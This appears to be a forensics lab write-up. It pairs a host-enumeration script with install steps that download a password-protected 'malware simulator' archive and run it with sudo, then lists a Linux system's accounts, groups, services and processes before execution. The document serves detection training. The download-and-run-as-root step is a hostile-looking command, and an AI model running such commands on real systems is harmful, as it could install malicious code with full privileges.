<!DOCTYPE html><html><head></head><body>
<h2>finder.sh script</h2>
<pre>echo "List User Accounts"
awk -F: '{print $1}' /etc/passwd | sort
echo "-------------------------------- Networks opening"
netstat -tulwnp
echo "--------------------------------- Local Groups Information"
cat /etc/group
echo "--------------------------------- services"
systemctl list-units --type=service
echo "--------------------------------- List Processes"
ps aux
echo "--------------------------------- List files:"
ls -la /tmp
ls -la /opt
echo "--------------------------------- List Update.custom"
systemctl list-units
echo "--------------------------------- CronJob"
crontab -l
echo "--------------------------------- suid"
find / -perm -4000
echo "--------------------------------- Malicious Commands"
cat ~/.bash_history</pre>
<hr>
<h3>Installing the Malware</h3>
<pre>
wget https://research.cyfidant.com/thuglyfeLinux.zip
unzip thuglyfeLinux.zip  (password is: password)
cd thuglyfeLinux
sudo ./thug_simulator
</pre>
<hr>
<h3>Differential of Post and Prior outputs</h3>
<h4>Creation of super user</h4>
<img width="100%" alt="image" src="https://github.com/user-attachments/assets/92275320-ef19-4924-a3d1-0d35f3d45364" />
<img width="100%" alt="image" src="https://github.com/user-attachments/assets/bf787849-a071-48f1-a43b-998fa4059572" />

<h4>thuglyfe log file</h4>
<img width="100%" alt="image" src="https://github.com/user-attachments/assets/90ed216a-7410-4fd3-a915-c72454de70a7" />
<h4>Creation of the new Service</h4>
<img width="100%" alt="image" src="https://github.com/user-attachments/assets/aa255df2-b1d2-4ff3-a72b-a56eeb064add" />
<h4>SSH Attack evidence</h4>
<img width="100%" alt="image" src="https://github.com/user-attachments/assets/c48b9de2-16cb-4c0f-80f1-632fb84660d4" />
<h4>Recent access to the user accounts</h4>
<img width="1050" height="458" alt="image" src="https://github.com/user-attachments/assets/60143dd2-e981-4ae0-b78a-aca9b4059587" />


<h4>.dat files</h4>
<pre>find / -name "*.dat" -type f -ctime 0 2>/dev/null</pre>
<img width="100%" alt="image" src="https://github.com/user-attachments/assets/2c6bba9f-2723-44ee-879f-9f773a2b5524" />








<br><hr><br><h3>Output of finder.sh post and following execution</h3>
<table><tr><td>Prior to Execution</td><td>Post Execution</td></tr>
<tr><td>
<pre>
List User Accounts
_apt
avahi
avahi-autoipd
backup
bin
champuser
colord
cups-pk-helper
daemon
dnsmasq
fwupd-refresh
games
gdm
geoclue
gnats
gnome-initial-setup
hplip
irc
kernoops
list
lp
mail
man
messagebus
news
nm-openvpn
nobody
proxy
pulse
root
rtkit
saned
speech-dispatcher
sssd
sync
sys
syslog
systemd-network
systemd-oom
systemd-resolve
systemd-timesync
tcpdump
tss
usbmux
uucp
uuidd
whoopsie
www-data
-------------------------------- Networks opening
Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name    
tcp        0      0 10.0.17.48:8001         0.0.0.0:*               LISTEN      721/velociraptor    
tcp        0      0 10.0.17.48:8003         0.0.0.0:*               LISTEN      721/velociraptor    
tcp        0      0 10.0.17.48:8889         0.0.0.0:*               LISTEN      721/velociraptor    
tcp        0      0 127.0.0.53:53           0.0.0.0:*               LISTEN      381/systemd-resolve 
tcp        0      0 127.0.0.1:631           0.0.0.0:*               LISTEN      645/cupsd           
tcp6       0      0 ::1:631                 :::*                    LISTEN      645/cupsd           
tcp6       0      0 :::8000                 :::*                    LISTEN      721/velociraptor    
udp        0      0 127.0.0.53:53           0.0.0.0:*                           381/systemd-resolve 
udp        0      0 0.0.0.0:5353            0.0.0.0:*                           491/avahi-daemon: r 
udp        0      0 0.0.0.0:51761           0.0.0.0:*                           491/avahi-daemon: r 
udp6       0      0 :::44447                :::*                                491/avahi-daemon: r 
udp6       0      0 :::5353                 :::*                                491/avahi-daemon: r 
raw6       0      0 :::58                   :::*                    7           496/NetworkManager  
--------------------------------- Local Groups Information
root:x:0:
daemon:x:1:
bin:x:2:
sys:x:3:
adm:x:4:syslog,champuser
tty:x:5:
disk:x:6:
lp:x:7:
mail:x:8:
news:x:9:
uucp:x:10:
man:x:12:
proxy:x:13:
kmem:x:15:
dialout:x:20:
fax:x:21:
voice:x:22:
cdrom:x:24:champuser
floppy:x:25:
tape:x:26:
sudo:x:27:champuser
audio:x:29:pulse
dip:x:30:champuser
www-data:x:33:
backup:x:34:
operator:x:37:
list:x:38:
irc:x:39:
src:x:40:
gnats:x:41:
shadow:x:42:
utmp:x:43:
video:x:44:
sasl:x:45:
plugdev:x:46:champuser
staff:x:50:
games:x:60:
users:x:100:
nogroup:x:65534:
systemd-journal:x:101:
systemd-network:x:102:
systemd-resolve:x:103:
crontab:x:104:
messagebus:x:105:
systemd-timesync:x:106:
input:x:107:
sgx:x:108:
kvm:x:109:
render:x:110:
syslog:x:111:
_ssh:x:112:
tss:x:113:
bluetooth:x:114:
ssl-cert:x:115:
uuidd:x:116:
systemd-oom:x:117:
tcpdump:x:118:
avahi-autoipd:x:119:
netdev:x:120:
avahi:x:121:
lpadmin:x:122:champuser
rtkit:x:123:
whoopsie:x:124:
sssd:x:125:
fwupd-refresh:x:126:
nm-openvpn:x:127:
scanner:x:128:saned
saned:x:129:
colord:x:130:
geoclue:x:131:
pulse:x:132:
pulse-access:x:133:
gdm:x:134:
lxd:x:135:champuser
champuser:x:1000:
sambashare:x:136:champuser
--------------------------------- services
  UNIT                                                  LOAD   ACTIVE SUB     DESCRIPTION
  accounts-daemon.service                               loaded active running Accounts Service
  acpid.service                                         loaded active running ACPI event daemon
  apparmor.service                                      loaded active exited  Load AppArmor profiles
  apport.service                                        loaded active exited  LSB: automatic crash report generation
  auditd.service                                        loaded active running Security Auditing Service
  avahi-daemon.service                                  loaded active running Avahi mDNS/DNS-SD Stack
  colord.service                                        loaded active running Manage, Install and Generate Color Profiles
  console-setup.service                                 loaded active exited  Set console font and keymap
  cron.service                                          loaded active running Regular background program processing daemon
  cups-browsed.service                                  loaded active running Make remote CUPS printers available locally
  cups.service                                          loaded active running CUPS Scheduler
  dbus.service                                          loaded active running D-Bus System Message Bus
  gdm.service                                           loaded active running GNOME Display Manager
  irqbalance.service                                    loaded active running irqbalance daemon
  kerneloops.service                                    loaded active running Tool to automatically collect and submit kernel crash signatures
  keyboard-setup.service                                loaded active exited  Set the console keyboard layout
  kmod-static-nodes.service                             loaded active exited  Create List of Static Device Nodes
  ModemManager.service                                  loaded active running Modem Manager
  networkd-dispatcher.service                           loaded active running Dispatcher daemon for systemd-networkd
  NetworkManager-wait-online.service                    loaded active exited  Network Manager Wait Online
  NetworkManager.service                                loaded active running Network Manager
  openvpn.service                                       loaded active exited  OpenVPN service
  packagekit.service                                    loaded active running PackageKit Daemon
  plymouth-quit-wait.service                            loaded active exited  Hold until boot process finishes up
  plymouth-read-write.service                           loaded active exited  Tell Plymouth To Write Out Runtime Data
  plymouth-start.service                                loaded active exited  Show Plymouth Boot Screen
  podman-restart.service                                loaded active exited  Podman Start All Containers With Restart Policy Set To Always
  polkit.service                                        loaded active running Authorization Manager
  power-profiles-daemon.service                         loaded active running Power Profiles daemon
  rsyslog.service                                       loaded active running System Logging Service
  rtkit-daemon.service                                  loaded active running RealtimeKit Scheduling Policy Service
  setvtrgb.service                                      loaded active exited  Set console scheme
  snapd.apparmor.service                                loaded active exited  Load AppArmor profiles managed internally by snapd
  snapd.seeded.service                                  loaded active exited  Wait until snapd is fully seeded
  snapd.service                                         loaded active running Snap Daemon
  switcheroo-control.service                            loaded active running Switcheroo Control Proxy service
  systemd-binfmt.service                                loaded active exited  Set Up Additional Binary Formats
  systemd-fsck@dev-disk-by\x2duuid-4015\x2d7165.service loaded active exited  File System Check on /dev/disk/by-uuid/4015-7165
  systemd-journal-flush.service                         loaded active exited  Flush Journal to Persistent Storage
  systemd-journald.service                              loaded active running Journal Service
  systemd-logind.service                                loaded active running User Login Management
  systemd-modules-load.service                          loaded active exited  Load Kernel Modules
  systemd-oomd.service                                  loaded active running Userspace Out-Of-Memory (OOM) Killer
  systemd-random-seed.service                           loaded active exited  Load/Save Random Seed
  systemd-remount-fs.service                            loaded active exited  Remount Root and Kernel File Systems
  systemd-resolved.service                              loaded active running Network Name Resolution
  systemd-sysctl.service                                loaded active exited  Apply Kernel Variables
  systemd-sysusers.service                              loaded active exited  Create System Users
  systemd-timesyncd.service                             loaded active running Network Time Synchronization
  systemd-tmpfiles-setup-dev.service                    loaded active exited  Create Static Device Nodes in /dev
  systemd-tmpfiles-setup.service                        loaded active exited  Create Volatile Files and Directories
  systemd-udev-trigger.service                          loaded active exited  Coldplug All udev Devices
  systemd-udevd.service                                 loaded active running Rule-based Manager for Device Events and Files
  systemd-update-utmp.service                           loaded active exited  Record System Boot/Shutdown in UTMP
  systemd-user-sessions.service                         loaded active exited  Permit User Sessions
  udisks2.service                                       loaded active running Disk Manager
  ufw.service                                           loaded active exited  Uncomplicated firewall
  unattended-upgrades.service                           loaded active running Unattended Upgrades Shutdown
  upower.service                                        loaded active running Daemon for power management
  user-runtime-dir@1000.service                         loaded active exited  User Runtime Directory /run/user/1000
  user@1000.service                                     loaded active running User Manager for UID 1000
  velociraptor.service                                  loaded active running Velociraprot linux amd64
  wpa_supplicant.service                                loaded active running WPA supplicant

LOAD   = Reflects whether the unit definition was properly loaded.
ACTIVE = The high-level unit activation state, i.e. generalization of SUB.
SUB    = The low-level unit activation state, values depend on unit type.
63 loaded units listed. Pass --all to see loaded but inactive units, too.
To show all installed unit files use 'systemctl list-unit-files'.
--------------------------------- List Processes
USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root           1  0.0  0.2 167888 13008 ?        Ss   11:08   0:07 /sbin/init splash
root           2  0.0  0.0      0     0 ?        S    11:08   0:00 [kthreadd]
root           3  0.0  0.0      0     0 ?        S    11:08   0:00 [pool_workqueue_release]
root           4  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-rcu_g]
root           5  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-rcu_p]
root           6  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-slub_]
root           7  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-netns]
root          10  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/0:0H-events_highpri]
root          12  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-mm_pe]
root          13  0.0  0.0      0     0 ?        I    11:08   0:00 [rcu_tasks_kthread]
root          14  0.0  0.0      0     0 ?        I    11:08   0:00 [rcu_tasks_rude_kthread]
root          15  0.0  0.0      0     0 ?        I    11:08   0:00 [rcu_tasks_trace_kthread]
root          16  0.0  0.0      0     0 ?        S    11:08   0:00 [ksoftirqd/0]
root          17  0.0  0.0      0     0 ?        I    11:08   0:04 [rcu_preempt]
root          18  0.0  0.0      0     0 ?        S    11:08   0:00 [migration/0]
root          19  0.0  0.0      0     0 ?        S    11:08   0:00 [idle_inject/0]
root          20  0.0  0.0      0     0 ?        S    11:08   0:00 [cpuhp/0]
root          21  0.0  0.0      0     0 ?        S    11:08   0:00 [cpuhp/1]
root          22  0.0  0.0      0     0 ?        S    11:08   0:00 [idle_inject/1]
root          23  0.0  0.0      0     0 ?        S    11:08   0:00 [migration/1]
root          24  0.0  0.0      0     0 ?        S    11:08   0:00 [ksoftirqd/1]
root          26  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/1:0H-events_highpri]
root          29  0.0  0.0      0     0 ?        S    11:08   0:00 [kdevtmpfs]
root          30  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-inet_]
root          31  0.6  0.0      0     0 ?        S    11:08   3:21 [kauditd]
root          32  0.0  0.0      0     0 ?        S    11:08   0:00 [khungtaskd]
root          33  0.0  0.0      0     0 ?        S    11:08   0:00 [oom_reaper]
root          35  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-write]
root          36  0.0  0.0      0     0 ?        S    11:08   0:04 [kcompactd0]
root          38  0.0  0.0      0     0 ?        SN   11:08   0:00 [ksmd]
root          39  0.0  0.0      0     0 ?        SN   11:08   0:00 [khugepaged]
root          40  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-kinte]
root          41  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-kbloc]
root          42  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-blkcg]
root          43  0.0  0.0      0     0 ?        S    11:08   0:00 [irq/9-acpi]
root          44  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-tpm_d]
root          45  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-ata_s]
root          46  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-md]
root          47  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-md_bi]
root          48  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-edac-]
root          49  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-devfr]
root          50  0.0  0.0      0     0 ?        S    11:08   0:00 [watchdogd]
root          51  0.0  0.0      0     0 ?        I<   11:08   0:11 [kworker/0:1H-kblockd]
root          52  0.0  0.0      0     0 ?        S    11:08   0:03 [kswapd0]
root          53  0.0  0.0      0     0 ?        S    11:08   0:00 [ecryptfs-kthread]
root          55  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-kthro]
root          56  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-acpi_]
root          57  0.0  0.0      0     0 ?        S    11:08   0:00 [scsi_eh_0]
root          58  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-scsi_]
root          59  0.0  0.0      0     0 ?        S    11:08   0:00 [scsi_eh_1]
root          60  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-scsi_]
root          61  0.0  0.0      0     0 ?        S    11:08   0:00 [scsi_eh_2]
root          62  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-scsi_]
root          66  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-mld]
root          67  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-ipv6_]
root          76  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-kstrp]
root          78  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/u7:0]
root          79  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/u8:0]
root          80  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/u9:0]
root          94  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-charg]
root         113  0.0  0.0      0     0 ?        I<   11:08   0:11 [kworker/1:1H-kblockd]
root         146  0.0  0.0      0     0 ?        I    11:08   0:12 [kworker/u4:1-ext4-rsv-conversion]
root         181  0.1  0.0      0     0 ?        S    11:08   0:38 [jbd2/sda3-8]
root         182  0.0  0.0      0     0 ?        I<   11:08   0:00 [kworker/R-ext4-]
root         221  0.1  5.3 469244 323656 ?       S<s  11:09   0:50 /lib/systemd/systemd-journald
root         253  0.0  0.1  26888  6992 ?        Ss   11:09   0:00 /lib/systemd/systemd-udevd
root         306  0.0  0.0      0     0 ?        I<   11:09   0:00 [kworker/R-ttm]
root         308  0.0  0.0      0     0 ?        I<   11:09   0:00 [kworker/R-crypt]
systemd+     378  0.1  0.1  14836  6528 ?        Ss   11:09   0:48 /lib/systemd/systemd-oomd
systemd+     381  0.0  0.2  26464 14192 ?        Ss   11:09   0:01 /lib/systemd/systemd-resolved
systemd+     385  0.0  0.1  89388  7040 ?        Ssl  11:09   0:00 /lib/systemd/systemd-timesyncd
root         391  2.3  0.0  11872  2692 ?        S<sl 11:09  12:34 /sbin/auditd
root         424  0.0  0.0      0     0 ?        S    11:09   0:00 [audit_prune_tree]
root         487  0.0  0.1 239908  7608 ?        Ssl  11:09   0:01 /usr/libexec/accounts-daemon
root         488  0.0  0.0   2816  1920 ?        Ss   11:09   0:00 /usr/sbin/acpid
avahi        491  0.0  0.0   7632  3712 ?        Ss   11:09   0:01 avahi-daemon: running [ubuntu-28.local]
root         493  0.0  0.0   9496  2688 ?        Ss   11:09   0:00 /usr/sbin/cron -f -P
message+     494  0.0  0.1  11120  6656 ?        Ss   11:09   0:02 @dbus-daemon --system --address=systemd: --nofork --nopidfile --systemd-activation --syslog-only
root         496  0.0  0.3 261108 18496 ?        Ssl  11:09   0:03 /usr/sbin/NetworkManager --no-daemon
root         502  0.0  0.0  82768  3712 ?        Ssl  11:09   0:01 /usr/sbin/irqbalance --foreground
root         506  0.0  0.3  41200 21248 ?        Ss   11:09   0:00 /usr/bin/python3 /usr/bin/networkd-dispatcher --run-startup-triggers
root         508  0.0  0.1 243096 11152 ?        Ssl  11:09   0:02 /usr/libexec/polkitd --no-debug
root         509  0.0  0.1 240068  7040 ?        Ssl  11:09   0:00 /usr/libexec/power-profiles-daemon
syslog       511  0.0  0.0 222404  5248 ?        Ssl  11:09   0:00 /usr/sbin/rsyslogd -n -iNONE
root         515  0.0  0.6 1849620 39012 ?       Ssl  11:09   0:05 /usr/lib/snapd/snapd
root         517  0.0  0.1 236380  6400 ?        Ssl  11:09   0:00 /usr/libexec/switcheroo-control
root         522  0.0  0.1  15400  7672 ?        Ss   11:09   0:00 /lib/systemd/systemd-logind
root         525  0.0  0.2 393080 12376 ?        Ssl  11:09   0:00 /usr/libexec/udisks2/udisksd
root         528  0.0  0.1  16504  6144 ?        Ss   11:09   0:00 /sbin/wpa_supplicant -u -s -O /run/wpa_supplicant
avahi        551  0.0  0.0   7444  1408 ?        S    11:09   0:00 avahi-daemon: chroot helper
root         580  0.0  0.1 317972 11832 ?        Ssl  11:09   0:00 /usr/sbin/ModemManager
root         593  0.0  1.0 6166548 61752 ?       Ssl  11:09   0:13 /usr/local/bin/velociraptor --config /root/server.config.yaml frontend -v
root         614  0.0  0.3 118192 23168 ?        Ssl  11:09   0:00 /usr/bin/python3 /usr/share/unattended-upgrades/unattended-upgrade-shutdown --wait-for-signal
root         641  0.0  0.1 241344  9088 ?        Ssl  11:09   0:00 /usr/sbin/gdm3
root         645  0.0  0.1  73028 12032 ?        Ss   11:09   0:00 /usr/sbin/cupsd -l
root         691  0.0  0.1 172068 10624 ?        Ssl  11:09   0:00 /usr/sbin/cups-browsed
kernoops     707  0.0  0.0  13092  2456 ?        Ss   11:09   0:00 /usr/sbin/kerneloops --test
kernoops     712  0.0  0.0  13092  2324 ?        Ss   11:09   0:00 /usr/sbin/kerneloops
root         721  0.2  1.4 6168788 90684 ?       Sl   11:09   1:24 /usr/local/bin/velociraptor --config /root/server.config.yaml frontend -v
rtkit        745  0.0  0.0 154004  3328 ?        SNsl 11:09   0:00 /usr/libexec/rtkit-daemon
root         968  0.0  0.1 242228  8448 ?        Ssl  11:09   0:00 /usr/libexec/upowerd
root         974  0.0  0.3 298380 18620 ?        Ssl  11:09   0:00 /usr/libexec/packagekitd
colord      1109  0.0  0.2 245376 12536 ?        Ssl  11:09   0:00 /usr/libexec/colord
root        1169  0.0  0.1 391920 11316 ?        Sl   11:09   0:00 gdm-session-worker [pam/gdm-password]
champus+    1173  0.0  0.1  17984 10368 ?        Ss   11:09   0:02 /lib/systemd/systemd --user
champus+    1174  0.0  0.0 169964  5340 ?        S    11:09   0:00 (sd-pam)
champus+    1180  0.0  0.0  39568  4864 ?        S<sl 11:09   0:00 /usr/bin/pipewire
champus+    1181  0.0  0.0  23456  4864 ?        Ssl  11:09   0:00 /usr/bin/pipewire-media-session
champus+    1182  0.0  0.3 2132512 19172 ?       S<sl 11:09   0:00 /usr/bin/pulseaudio --daemonize=no --log-target=journal
champus+    1193  0.0  0.1 240892  6812 ?        Sl   11:09   0:00 /usr/bin/gnome-keyring-daemon --daemonize --login
champus+    1201  0.0  0.1 162432  6144 tty2     Ssl+ 11:09   0:00 /usr/libexec/gdm-x-session --run-script env GNOME_SHELL_SESSION_MODE=ubuntu /usr/bin/gnome-session --session=ubuntu
champus+    1203  0.2  1.6 655052 99396 tty2     Sl+  11:09   1:19 /usr/lib/xorg/Xorg vt2 -displayfd 3 -auth /run/user/1000/gdm/Xauthority -nolisten tcp -background none -noreset -keeptty -novtswitch -verbose 3
champus+    1214  0.0  0.1  10320  6528 ?        Ss   11:09   0:02 /usr/bin/dbus-daemon --session --address=systemd: --nofork --nopidfile --systemd-activation --syslog-only
champus+    1215  0.0  0.1 612836  7552 ?        Ssl  11:09   0:00 /usr/libexec/xdg-document-portal
champus+    1218  0.0  0.1 236156  6272 ?        Ssl  11:09   0:00 /usr/libexec/xdg-permission-store
root        1224  0.0  0.0   2796  1792 ?        Ss   11:09   0:00 fusermount3 -o rw,nosuid,nodev,fsname=portal,auto_unmount,subtype=portal -- /run/user/1000/doc
champus+    1252  0.0  0.2 223044 13440 tty2     Sl+  11:09   0:00 /usr/libexec/gnome-session-binary --session=ubuntu
champus+    1341  0.0  0.1 309728  7936 ?        Ssl  11:09   0:00 /usr/libexec/at-spi-bus-launcher
champus+    1347  0.0  0.0   8564  4480 ?        S    11:09   0:00 /usr/bin/dbus-daemon --config-file=/usr/share/defaults/at-spi2/accessibility.conf --nofork --print-address 11 --address=unix:path=/run/user/1000/at-spi/bus_1
champus+    1390  0.0  0.0  91912  5120 ?        Ssl  11:09   0:00 /usr/libexec/gnome-session-ctl --monitor
champus+    1406  0.0  0.1 240648  7808 ?        Ssl  11:09   0:00 /usr/libexec/gvfsd
champus+    1418  0.0  0.1 380896  6656 ?        Sl   11:09   0:00 /usr/libexec/gvfsd-fuse /run/user/1000/gvfs -f
champus+    1423  0.0  0.2 519128 15232 ?        Ssl  11:09   0:00 /usr/libexec/gnome-session-binary --systemd-service --session=ubuntu
champus+    1468  1.4  5.0 4242500 305728 ?      Ssl  11:09   7:26 /usr/bin/gnome-shell
champus+    1516  0.0  0.3 583040 19584 ?        Sl   11:09   0:00 /usr/libexec/gnome-shell-calendar-server
champus+    1522  0.0  0.3 1072140 23296 ?       Ssl  11:09   0:00 /usr/libexec/evolution-source-registry
champus+    1530  0.0  0.5 597216 35584 ?        Sl   11:09   0:00 /usr/libexec/goa-daemon
champus+    1533  0.0  0.4 840468 27264 ?        Ssl  11:09   0:00 /usr/libexec/evolution-calendar-factory
champus+    1542  0.0  0.2 338404 13696 ?        Sl   11:09   0:00 /usr/libexec/goa-identity-service
champus+    1543  0.0  0.1 315892 10112 ?        Ssl  11:09   0:00 /usr/libexec/gvfs-udisks2-volume-monitor
champus+    1553  0.0  0.1 315212  7680 ?        Ssl  11:09   0:02 /usr/libexec/gvfs-afc-volume-monitor
champus+    1561  0.0  0.1 236460  6528 ?        Ssl  11:09   0:00 /usr/libexec/gvfs-mtp-volume-monitor
champus+    1563  0.0  0.0 156940  5888 ?        Ssl  11:09   0:00 /usr/libexec/dconf-service
champus+    1572  0.0  0.4 672364 26880 ?        Ssl  11:09   0:00 /usr/libexec/evolution-addressbook-factory
champus+    1573  0.0  0.1 236636  6656 ?        Ssl  11:09   0:00 /usr/libexec/gvfs-goa-volume-monitor
champus+    1577  0.0  0.1 237416  6912 ?        Ssl  11:09   0:00 /usr/libexec/gvfs-gphoto2-volume-monitor
champus+    1594  0.0  0.1 314868  8832 ?        Sl   11:09   0:00 /usr/libexec/gvfsd-trash --spawner :1.19 /org/gtk/gvfs/exec_spaw/0
champus+    1603  0.0  0.4 2599500 26372 ?       Sl   11:09   0:00 /usr/bin/gjs /usr/share/gnome-shell/org.gnome.Shell.Notifications
champus+    1606  0.0  0.1 162756  7808 ?        Sl   11:09   0:00 /usr/libexec/at-spi2-registryd --use-gnome-session
champus+    1618  0.0  0.0   2892  1664 ?        Ss   11:09   0:00 sh -c /usr/bin/ibus-daemon --panel disable $([ "$XDG_SESSION_TYPE" = "x11" ] && echo "--xim")
champus+    1619  0.0  0.1 310392  6656 ?        Ssl  11:09   0:00 /usr/libexec/gsd-a11y-settings
champus+    1622  0.0  0.1 315500 11812 ?        Sl   11:09   0:18 /usr/bin/ibus-daemon --panel disable --xim
champus+    1624  0.0  0.4 537204 25316 ?        Ssl  11:09   0:00 /usr/libexec/gsd-color
champus+    1630  0.0  0.2 375436 13568 ?        Ssl  11:09   0:00 /usr/libexec/gsd-datetime
champus+    1633  0.0  0.1 312080  7936 ?        Ssl  11:09   0:01 /usr/libexec/gsd-housekeeping
champus+    1634  0.0  0.3 341424 22508 ?        Ssl  11:09   0:00 /usr/libexec/gsd-keyboard
champus+    1638  0.0  0.4 717624 25796 ?        Ssl  11:09   0:00 /usr/libexec/gsd-media-keys
champus+    1640  0.0  0.4 525040 24312 ?        Ssl  11:09   0:00 /usr/libexec/gsd-power
champus+    1642  0.0  0.1 249872 10752 ?        Ssl  11:09   0:00 /usr/libexec/gsd-print-notifications
champus+    1643  0.0  0.1 232272  7552 ?        Sl   11:09   0:00 /usr/libexec/gsd-disk-utility-notify
champus+    1644  0.0  0.1 457856  6656 ?        Ssl  11:09   0:00 /usr/libexec/gsd-rfkill
champus+    1646  0.0  0.1 236292  6272 ?        Ssl  11:09   0:00 /usr/libexec/gsd-screensaver-proxy
champus+    1649  0.0  0.1 465780  9344 ?        Ssl  11:09   0:00 /usr/libexec/gsd-sharing
champus+    1654  0.0  0.1 312272  7552 ?        Ssl  11:09   0:00 /usr/libexec/gsd-smartcard
champus+    1657  0.0  0.9 762828 60304 ?        Sl   11:09   0:00 /usr/libexec/evolution-data-server/evolution-alarm-notify
champus+    1661  0.0  0.1 319312  8704 ?        Ssl  11:09   0:00 /usr/libexec/gsd-sound
champus+    1665  0.0  0.3 268020 22548 ?        Ssl  11:09   0:00 /usr/libexec/gsd-wacom
champus+    1674  0.0  0.3 343292 23932 ?        Ssl  11:09   0:00 /usr/libexec/gsd-xsettings
champus+    1693  0.0  0.1 237312  7296 ?        Sl   11:09   0:00 /usr/libexec/ibus-dconf
champus+    1695  0.0  0.4 272488 28020 ?        Sl   11:09   0:03 /usr/libexec/ibus-extension-gtk3
champus+    1701  0.0  0.3 194160 22968 ?        Sl   11:09   0:00 /usr/libexec/ibus-x11 --kill-daemon
champus+    1706  0.0  0.1 237264  7424 ?        Sl   11:09   0:00 /usr/libexec/ibus-portal
champus+    1723  0.0  0.2 342364 14208 ?        Sl   11:09   0:00 /usr/libexec/gsd-printer
champus+    1733  0.0  0.0  39136  4224 ?        Ss   11:09   0:00 /snap/snapd-desktop-integration/315/usr/bin/snapd-desktop-integration
champus+    1745  0.0  0.1 623772 11904 ?        Ssl  11:09   0:01 /usr/libexec/xdg-desktop-portal
champus+    1765  0.0  1.2 1395884 73560 ?       Ssl  11:09   0:02 /usr/libexec/xdg-desktop-portal-gnome
champus+    1851  0.0  0.4 2534008 26908 ?       Sl   11:09   0:00 /usr/bin/gjs /usr/share/gnome-shell/org.gnome.ScreenSaver
champus+    1855  0.0  1.1 915040 71320 ?        Sl   11:09   0:00 /snap/snapd-desktop-integration/315/usr/bin/snapd-desktop-integration
champus+    1874  0.0  0.1 163612  7424 ?        Sl   11:09   0:06 /usr/libexec/ibus-engine-simple
champus+    1875  0.0  0.5 719576 35448 ?        SNsl 11:09   0:01 /usr/libexec/tracker-miner-fs-3
champus+    1926  0.0  0.3 342028 22784 ?        Ssl  11:09   0:00 /usr/libexec/xdg-desktop-portal-gtk
champus+    1962  0.0  0.1 163048  6400 ?        Ssl  11:09   0:00 /usr/libexec/gvfsd-metadata
champus+    1997  0.0  0.5 537936 36096 ?        Sl   11:10   0:02 update-notifier
champus+    3887  0.0  0.0  41316  2944 ?        S    11:16   0:00 podman
champus+    9538  0.0  1.0 1203740 64236 ?       Sl   11:40   0:05 /usr/bin/nautilus --gapplication-service
champus+    9568  3.6 14.3 12403380 870936 ?     Sl   11:42  17:46 /snap/firefox/7177/usr/lib/firefox/firefox
champus+    9638  0.0  0.0  21072  2464 ?        Sl   11:42   0:00 /snap/firefox/7177/usr/lib/firefox/crashhelper 9568 9 /tmp/ 11
champus+    9701  0.0  0.4 299784 27520 ?        S    11:42   0:00 /snap/firefox/7177/usr/lib/firefox/firefox -contentproc -ipcHandle 0 -signalPipe 1 -initialChannelId {54ef713b-a611-4e84-9f06-df63f5debaf4} -parentPid 9568 -greomni /snap/firefox/7177/usr/lib/firefox/omni.ja -appomni /snap/firefox/7177/usr/lib/firefox/browser/omni.ja -appDir /snap/firefox/7177/usr/lib/firefox/browser 1 forkserver
champus+    9704  0.0  0.5 314180 36268 ?        Sl   11:42   0:00 /snap/firefox/7177/usr/lib/firefox/firefox -contentproc -parentBuildID 20251028100515 -prefsHandle 0:35969 -prefMapHandle 1:275119 -sandboxReporter 2 -chrootClient 3 -ipcHandle 4 -initialChannelId {232c0fd9-eff3-428d-9663-2763ef6a6ffb} -parentPid 9568 -crashReporter 5 -crashHelper 6 -appDir /snap/firefox/7177/usr/lib/firefox/browser 2 socket
champus+    9732  1.7  3.1 2538744 188336 ?      Sl   11:42   8:26 /snap/firefox/7177/usr/lib/firefox/firefox -contentproc -isForBrowser -prefsHandle 0:36141 -prefMapHandle 1:275119 -jsInitHandle 2:224660 -parentBuildID 20251028100515 -sandboxReporter 3 -chrootClient 4 -ipcHandle 5 -initialChannelId {2f719dbf-acd1-40e7-9c1f-45b26d269367} -parentPid 9568 -crashReporter 6 -crashHelper 7 -greomni /snap/firefox/7177/usr/lib/firefox/omni.ja -appomni /snap/firefox/7177/usr/lib/firefox/browser/omni.ja -appDir /snap/firefox/7177/usr/lib/firefox/browser 3 tab
champus+    9743  0.0  0.6 447228 41132 ?        Sl   11:42   0:00 /snap/firefox/7177/usr/lib/firefox/firefox -contentproc -parentBuildID 20251028100515 -prefsHandle 0:36141 -prefMapHandle 1:275119 -sandboxReporter 2 -chrootClient 3 -ipcHandle 4 -initialChannelId {83a6878e-195a-47e0-aa3f-fe4a5dfe3b7b} -parentPid 9568 -crashReporter 5 -crashHelper 6 -appDir /snap/firefox/7177/usr/lib/firefox/browser 4 rdd
champus+    9780  0.0  0.2 1765940 17792 ?       Sl   11:42   0:01 /usr/bin/snap userd
